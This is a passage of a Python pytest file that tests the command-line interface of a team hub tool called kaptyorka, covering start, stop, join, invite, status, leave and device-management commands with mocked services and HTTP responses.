    if args[0] == "invite" and status == 409:
        pytest.skip("a 409 from adding the person is expected: invite goes on")
    assert entry_with_exit(args) == 1
    out = capsys.readouterr()
    assert out.out == ""
    assert _one_sentence(out.err) == said


def test_cli_missing_argument_prints_usage_and_one_sentence(capsys):
    for args in (["invite"], ["people", "remove"], ["project"], ["grant", "bob"], ["fleet", "add"]):
        with pytest.raises(SystemExit) as e:
            entry_with(args)
        assert e.value.code == 2
        err = capsys.readouterr().err.strip().splitlines()
        assert err[0].startswith("usage: kaptyorka") and "error: the following arguments are required" in err[-1]
        assert "_cmd" not in err[-1]


def _start_with(monkeypatch, home, active, restart):
    paths.home().mkdir(parents=True, exist_ok=True)
    monkeypatch.setattr(cli, "_serve", lambda args: 0)
    monkeypatch.setattr(cli.service, "is_active", lambda name, **kw: active)
    monkeypatch.setattr(cli.service, "restart", restart)
    return entry_with_exit(["start", "--new-hub"])


def test_start_turns_the_bridge_back_on(monkeypatch, home, capsys):
    calls = []

    def restart(name, **kw):
        calls.append(name)
        return ["bridge started"]

    assert _start_with(monkeypatch, home, False, restart) in (0, None)
    assert calls == ["kaptyorka-bridge"]
    assert "bridge started" in capsys.readouterr().out


def test_start_leaves_a_running_bridge(monkeypatch, home):
    calls = []
    assert _start_with(monkeypatch, home, True, lambda name, **kw: calls.append(name) or []) in (0, None)
    assert calls == []


def test_start_without_bridge(monkeypatch, home):
    calls = []
    assert _start_with(monkeypatch, home, None, lambda name, **kw: calls.append(name) or []) in (0, None)
    assert calls == []


def test_start_reports_a_bridge_that_will_not_start(monkeypatch, home, capsys):
    def restart(name, **kw):
        raise cli.service.ServiceError("bridge broke")

    assert _start_with(monkeypatch, home, False, restart) == 1
    assert "bridge broke" in capsys.readouterr().err
    assert (paths.home() / "hub.json").exists()


# --- start, stop, update: once, and say so ---

def _units(monkeypatch, **active):
    """service.is_active from a dict {unit: True/False/None}; everything else is recorded."""
    calls = []
    monkeypatch.setattr(cli.service, "is_active",
                        lambda name, **kw: active.get(name.replace("kaptyorka-", ""), None))
    monkeypatch.setattr(cli.service, "restart", lambda name, **kw: calls.append(("restart", name)) or [f"{name} up"])
    monkeypatch.setattr(cli.service, "stop", lambda name, **kw: calls.append(("stop", name)) or [f"{name}: stopped"])
    monkeypatch.setattr(cli.service, "install", lambda name, argv, **kw: calls.append(("install", name)) or
                        [f"installed /x/{name}.service"])
    monkeypatch.setattr(cli, "_outbound_ip", lambda: "10.0.0.1")
    monkeypatch.setattr(paths, "is_local_address", lambda h: h == "10.0.0.1")
    return calls


def _hub_json(port=8765, host=None, manager=True):
    """A hub that already runs here (made before encryption was mandatory): hub.json, hub.db."""
    paths.home().mkdir(parents=True, exist_ok=True)
    (paths.home() / "hub.json").write_text(json.dumps({"port": port, "host": host, "manager": manager}))
    (paths.home() / "hub.db").touch()


def test_start_twice_does_not_restart(monkeypatch, home, capsys):
    calls = _units(monkeypatch, hub=True, bridge=True)
    _hub_json()
    assert entry_with_exit(["start"]) in (0, None)
    assert calls == []
    out = capsys.readouterr().out.splitlines()
    assert out[0] == "the hub is already running: http://10.0.0.1:8765"
    assert out[1].startswith("open the page: http://10.0.0.1:8765/#t=") and "keep this link private" in out[1]
    assert len(out) == 2


def test_start_already_running_still_turns_the_bridge_on(monkeypatch, home):
    calls = _units(monkeypatch, hub=True, bridge=False)
    _hub_json()
    assert entry_with_exit(["start"]) in (0, None)
    assert calls == [("restart", "kaptyorka-bridge")]


def test_start_manager_flag_on_running_hub_unblocks(monkeypatch, home, capsys):
    from kaptyorka.manager import ManagerStore
    from kaptyorka.store import Store

    calls = _units(monkeypatch, hub=True, bridge=True)
    _hub_json()
    s = Store(paths.home() / "hub.db", legacy_token=cli._token())
    mm = ManagerStore(s)
    mm.set_blocked("trust")
    assert mm.blocked()
    s.close()
    assert entry_with_exit(["start", "--manager"]) in (0, None)
    assert calls == [] and "already running" in capsys.readouterr().out
    s = Store(paths.home() / "hub.db", legacy_token=cli._token())
    assert not ManagerStore(s).blocked()
    s.close()


def test_start_on_a_member_machine_refused(monkeypatch, home, capsys):
    calls = _units(monkeypatch, bridge=False)
    paths.save_config({"hub": "http://other:1", "token": "t", "machine": "pc"})
    assert entry_with_exit(["start"]) == 1
    assert calls == []
    assert capsys.readouterr().err.strip() == (
        "this machine is joined to the hub at http://other:1; a team has one hub. To really run"
        " a second, separate hub here: kaptyorka leave, then kaptyorka start --new-hub")
    assert entry_with_exit(["start", "--new-hub"]) == 1 and calls == []  # the flag does not help


def test_start_on_the_hub_machine_after_tls_on(monkeypatch, home, capsys):
    """After `kaptyorka tls on` the hub machine's own config points at the https port: start (and
    --no-manager) must still know this is its own hub, not refuse it as another team's."""
    calls = _units(monkeypatch, hub=True, bridge=True)
    paths.home().mkdir(parents=True, exist_ok=True)
    (paths.home() / "hub.json").write_text(json.dumps({"port": 8765, "host": None, "manager": True,
                                                       "tls": {"mode": "both", "use": "https", "port": 8766}}))
    paths.save_config({"hub": "https://10.0.0.1:8766", "token": "t", "machine": "pc"})
    assert entry_with_exit(["start", "--no-manager"]) in (0, None)
    assert "a team has one hub" not in capsys.readouterr().err
    assert json.loads((paths.home() / "hub.json").read_text())["manager"] is False


def test_start_new_port_moves_this_machine(monkeypatch, home, capsys):
    calls = _units(monkeypatch, hub=True, bridge=True)
    _hub_json(port=8765)
    paths.save_config({"hub": "http://10.0.0.1:8765", "token": "t", "machine": "pc"})
    assert entry_with_exit(["start", "--port", "9000"]) in (0, None)
    assert paths.load_config() == {"hub": "http://10.0.0.1:9000", "token": "t", "machine": "pc"}
    assert ("install", "kaptyorka-hub") in calls and ("restart", "kaptyorka-bridge") in calls
    assert capsys.readouterr().out.splitlines()[0] == "hub restarted: http://10.0.0.1:9000"


def test_first_start_output(monkeypatch, home, capsys):
    calls = _units(monkeypatch)
    assert entry_with_exit(["start", "--new-hub"]) in (0, None)
    out, err = capsys.readouterr()
    lines = out.splitlines()
    assert lines[0] == "hub running: https://10.0.0.1:8766"  # encrypted from the start
    assert lines[1].startswith("open the page: https://10.0.0.1:8766/#t=") and "keep this link private" in lines[1]
    assert lines[2] == "invite a teammate: kaptyorka invite <name>"
    assert lines[3] == "set up the agent tools on this machine too: kaptyorka join"
    assert lines[4] == cli.MANAGER_NOTE
    assert "installed" not in out + err and "join --hub" not in out
    assert calls == [("install", "kaptyorka-hub")]


def _first_start(monkeypatch):
    _units(monkeypatch)
    served = []
    monkeypatch.setattr(cli, "_serve", lambda args: served.append(args) or 0)
    monkeypatch.setattr("builtins.input", lambda q: pytest.fail("never asks: agents answer prompts"))
    return served


@pytest.mark.parametrize("tty", [True, False])
def test_first_start_needs_new_hub_and_creates_nothing_without_it(monkeypatch, home, capsys, tty):
    served = _first_start(monkeypatch)
    monkeypatch.setattr(cli.sys.stdin, "isatty", lambda: tty, raising=False)
    assert entry_with_exit(["start"]) == 1
    assert served == []
    err = capsys.readouterr().err
    assert err.startswith("This creates a NEW hub: a new team with you as its admin. To add this"
                          " machine to an existing team, stop and run `kaptyorka join <link>`")
    assert "kaptyorka start --new-hub" in err
    assert not (paths.home() / "hub.json").exists() and not (paths.home() / "hub.db").exists()
    assert not paths.config_path().exists()


def test_first_start_with_new_hub_goes_on(monkeypatch, home):
    served = _first_start(monkeypatch)
    assert entry_with_exit(["start", "--new-hub"]) in (0, None)
    assert len(served) == 1 and (paths.home() / "hub.json").exists()


def test_start_with_a_hub_here_needs_no_flag(monkeypatch, home):
    served = _first_start(monkeypatch)
    _hub_json()
    assert entry_with_exit(["start"]) in (0, None)
    assert len(served) == 1


def test_restart_output_is_one_line(monkeypatch, home, capsys):
    _units(monkeypatch, hub=True, bridge=True)
    _hub_json(port=8765)
    assert entry_with_exit(["start", "--port", "9001"]) in (0, None)
    out = capsys.readouterr().out.splitlines()
    assert out[0] == "hub restarted: http://10.0.0.1:9001" and len(out) == 3
    assert out[2] == cli.TLS_OFF  # a hub made before encryption was mandatory
    assert "MANAGER" not in "".join(out) and "manager:" not in "".join(out)


def test_stop_already_stopped(monkeypatch, capsys):
    calls = _units(monkeypatch, hub=False, bridge=False)
    assert entry_with_exit(["stop"]) in (0, None)
    assert capsys.readouterr().out.splitlines() == ["bridge already stopped", "hub already stopped"]
    assert calls == []


def test_stop_hub_machine_warns_the_team(monkeypatch, capsys):
    calls = _units(monkeypatch, hub=True, bridge=True)
    assert entry_with_exit(["stop"]) in (0, None)
    assert capsys.readouterr().out.splitlines() == [
        "bridge stopped", "hub stopped", "teammates cannot reach the hub until: kaptyorka start"]
    assert calls == [("stop", "kaptyorka-bridge"), ("stop", "kaptyorka-hub")]


def test_stop_member_machine(monkeypatch, capsys):
    _units(monkeypatch, bridge=True)  # no hub unit here
    assert entry_with_exit(["stop"]) in (0, None)
    assert capsys.readouterr().out.splitlines() == ["bridge stopped"]


def _pipx(monkeypatch, tmp_path, new_version):
    venv = tmp_path / "venv"
    venv.mkdir()
    (venv / "pipx_metadata.json").write_text("{}")
    monkeypatch.setattr(sys, "prefix", str(venv))

    def run(cmd, **kw):
        out = f"kaptyorka {new_version}\n" if cmd[-1] == "--version" else ""
        return subprocess.CompletedProcess(cmd, 0, out, "")
    return run


def test_update_already_latest(monkeypatch, tmp_path, capsys):
    calls = _units(monkeypatch, hub=True, bridge=True)
    assert cli._update(None, run=_pipx(monkeypatch, tmp_path, cli.__version__)) == 0
    assert capsys.readouterr().out.strip() == f"kaptyorka {cli.__version__} is already the latest"
    assert calls == []


def test_update_on_a_member_machine_is_silent_about_the_hub(monkeypatch, tmp_path, capsys):
    calls = _units(monkeypatch, bridge=True)
    assert cli._update(None, run=_pipx(monkeypatch, tmp_path, "99.0.0")) == 0
    out = capsys.readouterr().out
    assert out.splitlines()[0] == f"kaptyorka {cli.__version__} -> 99.0.0"
    assert "hub" not in out and "not installed" not in out


# --- join: no surprises ---

def test_join_invite_same_hub_refused(monkeypatch, home, capsys):
    from kaptyorka import join

    paths.save_config({"hub": "http://h:1", "token": "adm", "machine": "pc"})
    calls = []
    monkeypatch.setattr(http, "request", lambda *a, **k: calls.append(a) or (200, {}))
    monkeypatch.setattr(join, "main", lambda *a, **k: calls.append("join") or 0)
    assert entry_with_exit(["join", "http://h:1/i/CODE123"]) == 1
    assert [c[1] for c in calls if c != "join"] == ["http://h:1/api/feed"]  # only the token check
    assert "join" not in calls  # the invite is not redeemed
    assert paths.load_config() == {"hub": "http://h:1", "token": "adm", "machine": "pc"}
    assert capsys.readouterr().err.strip() == (
        "this machine is already joined to http://h:1 as pc. To repair it: kaptyorka join")


def test_join_invite_same_hub_refused_calls(monkeypatch, home):
    from kaptyorka import join

    paths.save_config({"hub": "http://h:1", "token": "adm", "machine": "pc"})
    calls = []

    def fake(method, url, token, body=None, **kw):
        calls.append((method, url))
        return (200, {}) if url.endswith("/api/feed") else (400, "no")

    monkeypatch.setattr(http, "request", fake)
    assert entry_with_exit(["join", "http://h:1/i/CODE123"]) == 1
    assert calls == [("GET", "http://h:1/api/feed")]  # no redeem


def test_join_invite_same_hub_with_refused_token_redeems(monkeypatch, home):
    from kaptyorka import join

    paths.save_config({"hub": "http://h:1", "token": "dead", "machine": "pc"})
    calls = []

    def fake(method, url, token, body=None, **kw):
        calls.append((method, url))
        if url.endswith("/api/feed"):
            return 401, "no"
        return 200, {"token": "new", "secret": "sec", "hub": "http://h:1"}

    monkeypatch.setattr(http, "request", fake)
    monkeypatch.setattr(join, "main", lambda *a, **k: 0)
    assert entry_with_exit(["join", "http://h:1/i/CODE123", "--name", "pc"]) in (0, None)
    assert ("POST", "http://h:1/i/CODE123") in calls
    assert paths.load_config()["token"] == "new"


def test_join_invite_other_hub_moves(monkeypatch, home, capsys):
    from kaptyorka import join

    paths.save_config({"hub": "http://old:1", "token": "adm", "machine": "pc"})
    monkeypatch.setattr(http, "request", lambda *a, **k: (
        200, {"token": "tok", "secret": "sec", "hub": "http://h:2"}))
    monkeypatch.setattr(join, "main", lambda *a, **k: print("joined") or 0)
    assert entry_with_exit(["join", "http://h:2/i/CODE123", "--name", "pc"]) in (0, None)
    assert capsys.readouterr().out.splitlines() == ["moved from http://old:1 to http://h:2", "joined"]


# --- small output fixes ---

def test_invite_new_person_says_added(monkeypatch, home, capsys):
    paths.save_config({"hub": "http://h:1", "token": "adm", "machine": "pc"})

    def fake(method, url, token, body=None, **kw):
        if url.endswith("/api/people"):
            return 200, {}
        return 200, {"code": "C", "url": "http://h:1/i/C"}

    monkeypatch.setattr(http, "request", fake)
    assert entry_with_exit(["invite", "ann"]) == 0
    assert capsys.readouterr().out.splitlines() == [
        "added ann to the team", "send this link to ann (works once, for 7 days): http://h:1/i/C"]


def test_who_empty_and_ages(monkeypatch, home, capsys):
    paths.save_config({"hub": "http://h:1", "token": "adm", "machine": "pc"})
    feed = {"agents": []}
    monkeypatch.setattr(http, "request", lambda *a, **k: (200, feed))
    assert entry_with_exit(["who"]) == 0
    assert capsys.readouterr().out == "nobody is online\n"
    feed["agents"] = [{"name": n, "status": "idle", "last_seen_s": s}
                      for n, s in (("a", 12), ("b", 300), ("c", 3 * 3600 + 5), ("d", 2 * 86400))]
    assert entry_with_exit(["who"]) == 0
    out = capsys.readouterr().out
    for age in ("12s ago", "5m ago", "3h ago", "2d ago"):
        assert age in out


def test_fleet_list_empty(monkeypatch, home, capsys):
    paths.save_config({"hub": "http://h:1", "token": "adm", "machine": "pc"})
    monkeypatch.setattr(http, "request", lambda *a, **k: (200, []))
    assert entry_with_exit(["fleet", "list"]) == 0
    assert capsys.readouterr().out == "no machines yet\n"


def test_start_refused_on_member_with_old_hub_files(monkeypatch, home, capsys):
    _units(monkeypatch, hub=False, bridge=True)
    served = []
    monkeypatch.setattr(cli, "_serve", lambda args: served.append(args) or 0)
    (paths.home() / "hub.json").write_text('{"port": 8765}')
    paths.save_config({"hub": "http://10.0.0.9:8765", "token": "t", "machine": "pc"})
    assert entry_with_exit(["start"]) == 1
    assert served == []
    assert "joined to the hub at http://10.0.0.9:8765" in capsys.readouterr().err


def test_start_on_own_hub_still_runs(monkeypatch, home):
    _units(monkeypatch, hub=False, bridge=True)
    served = []
    monkeypatch.setattr(cli, "_serve", lambda args: served.append(args) or 0)
    (paths.home() / "hub.json").write_text('{"port": 8765}')
    paths.save_config({"hub": "http://10.0.0.1:8765", "token": "t", "machine": "pc"})
    assert entry_with_exit(["start"]) in (0, None)
    assert len(served) == 1


def test_start_on_own_hub_at_a_second_local_address(monkeypatch, home):
    _units(monkeypatch, hub=False, bridge=True)
    served = []
    monkeypatch.setattr(cli, "_serve", lambda args: served.append(args) or 0)
    monkeypatch.setattr(paths, "outbound_ip", lambda: "10.0.0.1")
    monkeypatch.setattr(paths, "is_local_address", lambda h: h in ("10.0.0.1", "10.0.0.2"))
    (paths.home() / "hub.json").write_text('{"port": 8765}')
    paths.save_config({"hub": "http://10.0.0.2:8765", "token": "t", "machine": "pc"})
    assert entry_with_exit(["start"]) in (0, None)
    assert len(served) == 1


# --- status ---

def _joined(hub="http://10.0.0.1:8765"):
    paths.save_config({"hub": hub, "token": "t", "machine": "box-1"})


def test_status_not_joined(home, capsys):
    assert entry_with_exit(["status"]) == 1
    assert capsys.readouterr().out == "not joined: kaptyorka join <invite link>\n"


def test_status_member_bridge_running(monkeypatch, home, capsys):
    _joined("http://10.0.0.9:8765")
    _units(monkeypatch, bridge=True)
    monkeypatch.setattr(http, "request", lambda *a, **k: (403, "admin only"))
    assert entry_with_exit(["status"]) == 0
    assert capsys.readouterr().out == ("joined to http://10.0.0.9:8765 as box-1\nbridge: running\n"
                                       "open your page: kaptyorka page\n")


def test_status_hub_machine_with_manager_asleep(monkeypatch, home, capsys):
    _joined()
    _hub_json()
    _units(monkeypatch, bridge=True, hub=True)
    monkeypatch.setattr(http, "request", lambda *a, **k: (200, {"manager_state": "asleep", "manager_reason": ""}))
    assert entry_with_exit(["status"]) == 0
    assert capsys.readouterr().out == ("joined to http://10.0.0.1:8765 as box-1\nbridge: running\n"
                                       f"hub: running\n{cli.TLS_OFF}\nmanager: asleep\n"
                                       "open your page: kaptyorka page\n")


def test_status_shows_the_manager_when_settings_are_admin_only(monkeypatch, home, capsys):
    _joined()
    _hub_json()
    _units(monkeypatch, bridge=True, hub=True)

    def req(method, url, *a, **k):
        if url.endswith("/api/settings"):
            return 403, "admin only"
        return 200, {"manager": "up"}
    monkeypatch.setattr(http, "request", req)
    assert entry_with_exit(["status"]) == 0
    assert "manager: running\n" in capsys.readouterr().out


def test_status_manager_off_is_ok(monkeypatch, home, capsys):
    _joined()
    _hub_json()
    _units(monkeypatch, bridge=True, hub=True)
    monkeypatch.setattr(http, "request", lambda *a, **k: (200, {"manager_state": "off", "manager_reason": ""}))
    assert entry_with_exit(["status"]) == 0
    assert capsys.readouterr().out.splitlines()[-2] == "manager: off"


def test_status_shows_the_managers_model_and_effort(monkeypatch, home, capsys):
    _joined()
    _hub_json()
    _units(monkeypatch, bridge=True, hub=True)
    monkeypatch.setattr(http, "request", lambda *a, **k: (200, {
        "manager_state": "up", "manager_model": "claude-opus-5-5", "manager_effort": "medium"}))
    assert entry_with_exit(["status"]) == 0
    assert "manager: running (model claude-opus-5-5, effort medium)\n" in capsys.readouterr().out


def test_status_shows_a_blocked_reply_and_the_restart(monkeypatch, home, capsys):
    _joined()
    _hub_json()
    _units(monkeypatch, bridge=True, hub=True)
    why = "reply blocked by the model's safety filter at 08:08, restarted"
    monkeypatch.setattr(http, "request", lambda *a, **k: (200, {"manager_state": "up",
                                                                "manager_reason": why}))
    assert entry_with_exit(["status"]) == 0
    assert f"manager: running; {why}\n" in capsys.readouterr().out


def test_status_shows_the_managers_load(monkeypatch, home, capsys):
    _joined()
    _hub_json()
    _units(monkeypatch, bridge=True, hub=True)
    load = "3 messages in the last hour, median reply 40 s, 1 waiting; task list saved 5 min ago"
    monkeypatch.setattr(http, "request", lambda *a, **k: (200, {"manager_state": "up",
                                                                "manager_load": load}))
    assert entry_with_exit(["status"]) == 0
    assert capsys.readouterr().out.splitlines()[-3:-1] == ["manager: running",
                                                           "manager load: " + load]


def test_status_token_refused(monkeypatch, home, capsys):
    _joined("http://10.0.0.9:8765")
    _units(monkeypatch, bridge=True)
    monkeypatch.setattr(http, "request", lambda *a, **k: (401, "unauthorized"))
    assert entry_with_exit(["status"]) == 1
    assert capsys.readouterr().out.splitlines()[-2] == (
        "hub: refused this machine's token (ask your admin for a new invite link, then: kaptyorka join <link>)")


def test_status_foreground_hub_counts_as_running(monkeypatch, home, capsys):
    _joined()
    _hub_json()
    _units(monkeypatch, bridge=True, hub=False)
    monkeypatch.setattr(http, "request", lambda *a, **k: (200, {"manager_state": "up", "manager_reason": ""}))
    assert entry_with_exit(["status"]) == 0
    assert capsys.readouterr().out.splitlines()[2:] == ["hub: running", cli.TLS_OFF, "manager: running",
                                                       "open your page: kaptyorka page"]


def test_status_hub_unreachable(monkeypatch, home, capsys):
    _joined("http://10.0.0.9:8765")

    def boom(*a, **k):
        raise http.HubUnreachable("x")

    _units(monkeypatch, bridge=True)
    monkeypatch.setattr(http, "request", boom)
    assert entry_with_exit(["status"]) == 1
    assert capsys.readouterr().out.splitlines()[-2] == "hub: not reachable at http://10.0.0.9:8765"


def test_status_bridge_stopped_exit_1(monkeypatch, home, capsys):
    _joined("http://10.0.0.9:8765")
    _units(monkeypatch, bridge=False)
    monkeypatch.setattr(http, "request", lambda *a, **k: (403, "admin only"))
    assert entry_with_exit(["status"]) == 1
    assert "bridge: stopped (kaptyorka join turns it back on)" in capsys.readouterr().out


def test_start_after_stop_says_started(monkeypatch, home, capsys):
    _units(monkeypatch, hub=False, bridge=True)
    monkeypatch.setattr(cli, "_admin_device", lambda t: "tok")
    monkeypatch.setattr(cli, "_token", lambda: "legacy")
    _hub_json()
    assert entry_with_exit(["start"]) in (0, None)
    assert capsys.readouterr().out.startswith("hub started: http://10.0.0.1:8765")


# --- leave on the hub machine ---

def _leave_setup(monkeypatch, state, hub="http://10.0.0.1:8765"):
    _joined(hub)
    _hub_json()
    monkeypatch.setattr(paths, "is_local_address", lambda h: h == "10.0.0.1")
    monkeypatch.setattr(http, "request", lambda *a, **k: (200, {"manager_state": state}))
    from kaptyorka import remove
    calls = []
    monkeypatch.setattr(remove, "leave", lambda: calls.append(1) or 0)
    return calls


def _ns(yes=False):
    import argparse
    return argparse.Namespace(yes=yes)


WARN = "this machine runs the hub's manager; leaving stops it until you join again."


def test_leave_hub_manager_on_tty_no_aborts(monkeypatch, home, capsys):
    calls = _leave_setup(monkeypatch, "up")
    asked = []
    assert cli._leave(_ns(), isatty=True, ask=lambda q: asked.append(q) or "n") == 0
    assert asked == [WARN + " Leave anyway? [y/N] "] and not calls
    assert capsys.readouterr().out == "nothing changed\n"


def test_leave_hub_manager_on_tty_yes_leaves(monkeypatch, home):
    calls = _leave_setup(monkeypatch, "asleep")
    assert cli._leave(_ns(), isatty=True, ask=lambda q: "y") == 0
    assert calls == [1]


def test_leave_hub_manager_on_without_tty_refuses(monkeypatch, home, capsys):
    calls = _leave_setup(monkeypatch, "up")
    assert cli._leave(_ns(), isatty=False) == 1
    assert not calls
    assert capsys.readouterr().err == WARN + " add --yes to leave anyway\n"


def test_leave_yes_flag_skips_the_question(monkeypatch, home):
    calls = _leave_setup(monkeypatch, "up")
    assert cli._leave(_ns(yes=True), isatty=False) == 0
    assert calls == [1]


def test_leave_hub_manager_off_no_prompt(monkeypatch, home):
    calls = _leave_setup(monkeypatch, "off")
    assert cli._leave(_ns(), isatty=False) == 0
    assert calls == [1]


def test_leave_member_machine_no_prompt(monkeypatch, home):
    calls = _leave_setup(monkeypatch, "up", hub="http://10.0.0.9:8765")
    assert cli._leave(_ns(), isatty=False) == 0
    assert calls == [1]


def test_cli_people_revoke_one_device(admin_hub, capsys):
    admin_hub["answers"][("GET", "/api/people")] = (200, [{"name": "bob", "role": "member", "devices": [
        {"id": 7, "name": "laptop", "revoked_at": None}, {"id": 8, "name": "desk", "revoked_at": None}]}])
    assert entry_with_exit(["people", "revoke", "bob", "desk"]) == 0
    assert admin_hub["calls"][-1] == ("POST", "/api/devices/8/revoke", {})
    assert capsys.readouterr().out.strip() == "desk of bob is signed out"
    assert entry_with_exit(["people", "revoke", "bob", "phone"]) == 1
    assert capsys.readouterr().err.strip() == "bob has no device named phone (devices: laptop, desk)"


def test_cli_shared_token_on_off(admin_hub, capsys):
    assert entry_with_exit(["shared-token", "on"]) == 0
    assert admin_hub["calls"][-1] == ("POST", "/api/legacy/on", {})
    assert capsys.readouterr().out.strip() == "the shared token is on"


def test_page_prints_the_link_and_opens_it_where_there_is_a_screen(monkeypatch, home, capsys):
    import webbrowser

    _joined("http://10.0.0.9:8765")

    def unreachable(*a, **k):  # no hub there: answer at once instead of a 5 s network timeout
        raise http.HubUnreachable("http://10.0.0.9:8765")
    monkeypatch.setattr(http, "request", unreachable)
    opened = []
    monkeypatch.setattr(webbrowser, "open", lambda url: opened.append(url) or True)
    monkeypatch.setattr(sys, "platform", "linux")
    monkeypatch.setenv("DISPLAY", ":0")
    assert entry_with_exit(["page"]) == 0
    token = paths.load_config()["token"]
    assert opened == [f"http://10.0.0.9:8765/#t={token}"]
    out = capsys.readouterr().out
    assert f"http://10.0.0.9:8765/#t={token}" in out and "opened in your browser" in out
    # over ssh, no screen: only the link, never a text browser in the terminal
    monkeypatch.delenv("DISPLAY")
    monkeypatch.delenv("WAYLAND_DISPLAY", raising=False)
    assert entry_with_exit(["page"]) == 0
    assert len(opened) == 1 and "opened" not in capsys.readouterr().out


def test_page_not_joined(home, capsys):
    assert entry_with_exit(["page"]) == 1
    assert capsys.readouterr().out == "not joined: kaptyorka join <invite link>\n"


def test_cli_machine_team_and_move(admin_hub, capsys):
    admin_hub["answers"][("POST", "/api/team-machines")] = (200, {
        "name": "jet-1", "url": "http://h/i/c", "command": "kaptyorka join http://h/i/c"})
    assert entry_with_exit(["machine", "team", "jet-1"]) == 0
    assert capsys.readouterr().out.splitlines() == [
        "team machine jet-1 added; on its shared account, run:", "kaptyorka join http://h/i/c"]
    admin_hub["answers"][("GET", "/api/team/machines")] = (200, [
        {"host": "pc", "devices": [{"id": 7, "name": "laptop", "person": "bob"}]},
        {"host": "pc2", "devices": [{"id": 8, "name": "twin", "person": "bob"},
                                    {"id": 9, "name": "twin", "person": "carol"}]}])
    admin_hub["answers"][("POST", "/api/devices/7/move")] = (200, {
        "device": "laptop", "from": "bob", "to": "carol"})
    assert entry_with_exit(["machine", "move", "laptop", "carol"]) == 0
    assert capsys.readouterr().out.strip() == "moved laptop from bob to carol"
    assert ("POST", "/api/devices/7/move", {"person": "carol"}) in admin_hub["calls"]
    assert entry_with_exit(["machine", "move", "twin", "carol"]) == 1
    assert "2 machines are named twin; use the id: 8 (bob), 9 (carol)" in capsys.readouterr().err
    assert entry_with_exit(["machine", "move", "nope", "carol"]) == 1
    assert capsys.readouterr().err.strip() == "no machine named nope"


def test_join_invite_same_hub_says_rejoined(monkeypatch, home, capsys):
    from kaptyorka import join

    paths.save_config({"hub": "http://h:2/", "token": "old", "machine": "pc"})

    def fake(method, url, token, body=None, **kw):
        if url.endswith("/api/feed"):
            return 401, "no"  # the old token no longer works: the invite is used
        return 200, {"token": "tok", "secret": "sec", "hub": "http://h:2"}
    monkeypatch.setattr(http, "request", fake)
    monkeypatch.setattr(join, "main", lambda *a, **k: print("joined") or 0)
    assert entry_with_exit(["join", "http://h:2/i/CODE123", "--name", "pc"]) in (0, None)
    assert capsys.readouterr().out.splitlines() == ["rejoined http://h:2", "joined"]


def test_cli_people_role_help_says_how_to_recover(capsys):
    assert entry_with_exit(["people", "role", "-h"]) == 0
    assert ("Lost every admin? On the hub machine run `kaptyorka people role <you> admin --hub-key`."
            in capsys.readouterr().out)


def test_start_after_a_restore_never_asks(monkeypatch, home):
    served = _first_start(monkeypatch)
    (paths.home() / "hub.db").write_bytes(b"")
    assert entry_with_exit(["start"]) in (0, None) and len(served) == 1
